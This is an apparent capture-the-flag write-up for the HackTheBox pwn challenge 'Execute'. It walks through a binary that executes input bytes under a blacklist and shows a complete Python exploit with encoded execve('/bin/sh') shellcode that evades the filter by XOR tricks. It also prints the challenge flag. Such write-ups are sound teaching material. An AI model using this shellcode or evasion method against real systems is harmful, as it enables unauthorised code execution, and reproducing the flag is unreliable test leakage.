# HTB Pwn - Execute

## Challenge Information

- **Category:** Pwn
- **Difficulty:** Easy
- **Target:** `154.57.x.x:33507`
- **Scenario:** Can you feed the hungry code?

## Enumeration

The challenge provides a small ELF binary and its C source code. The important part of the source is:

```c
char buf[62];
char blacklist[] = "\x3b\x54\x62\x69\x6e\x73\x68\xf6\xd2\xc0\x5f\xc9\x66\x6c\x61\x67";

int size = read(0, buf, 60);

if(!check(blacklist, buf, size, strlen(blacklist))) {
    puts("Hehe, told you... won't accept everything");
    exit(1337);
}

((void (*)())buf)();
```

The program reads up to 60 bytes into `buf` and then directly calls the buffer as a function. The binary is compiled with an executable stack:

```bash
gcc execute.c -z execstack -o execute
```

This means we can provide shellcode and have it executed immediately.

## Understanding the blacklist

The `check()` function compares every byte of the input against the bytes in `blacklist`:

```c
int check(char *a, char *b, int size, int op) {
    for(int i = 0; i < op; i++) {
        for(int j = 0; j < size-1; j++) {
            if(a[i] == b[j])
                return 0;
        }
    }

    return 1337;
}
```

The blacklist includes the normal `execve` syscall byte (`0x3b`), as well as characters from strings such as `binsh` and `flag`. Therefore, a regular `/bin/sh` shellcode would be rejected.

The workaround is to encode the forbidden byte and restore it at runtime. The payload below uses the syscall number `0x3a`, then flips the least significant bit with:

```asm
xor eax, 1
```

This changes `0x3a` into `0x3b` only after the blacklist check has completed.

## Exploit payload

The following Python script connects to the service, sends shellcode that executes `/bin/sh`, and then reads the flag:

```python
import socket

HOST = "154.57.x.x"
PORT = 33507

payload = bytes.fromhex(
    "48bfd09d9691d08c97ff"
    "4883f7ff"
    "57"
    "4889e7"
    "50"
    "4889c6"
    "4889c2"
    "b83a000000"
    "4883f001"
    "0f05"
)

io = socket.create_connection((HOST, PORT))
print(io.recv(1024).decode(errors="replace"), end="")

io.sendall(payload)
io.sendall(b"cat /flag* 2>/dev/null; cat flag* 2>/dev/null; echo DONE\n")

print(io.recv(4096).decode(errors="replace"))
```

The shellcode performs the following operations:

1. Loads an encoded `/bin/sh` string into `RDI`.
2. Decodes it using `xor rdi, -1`.
3. Places a pointer to the string on the stack.
4. Sets `RDI`, `RSI`, and `RDX` for `execve`.
5. Builds the forbidden syscall number `0x3b` at runtime.
6. Executes the syscall.

The payload is shorter than the 60-byte input limit and contains none of the blacklisted bytes.

## Flag

```text
HTB{becaac5fce33e3cfbc0461c977e29da9}
```

## Takeaways

- Never execute user-controlled input as code.
- An executable stack makes shellcode injection straightforward.
- Static byte blacklists are fragile and can often be bypassed with runtime encoding or arithmetic.
- Filtering syscall bytes is not a substitute for proper memory protections and sandboxing.
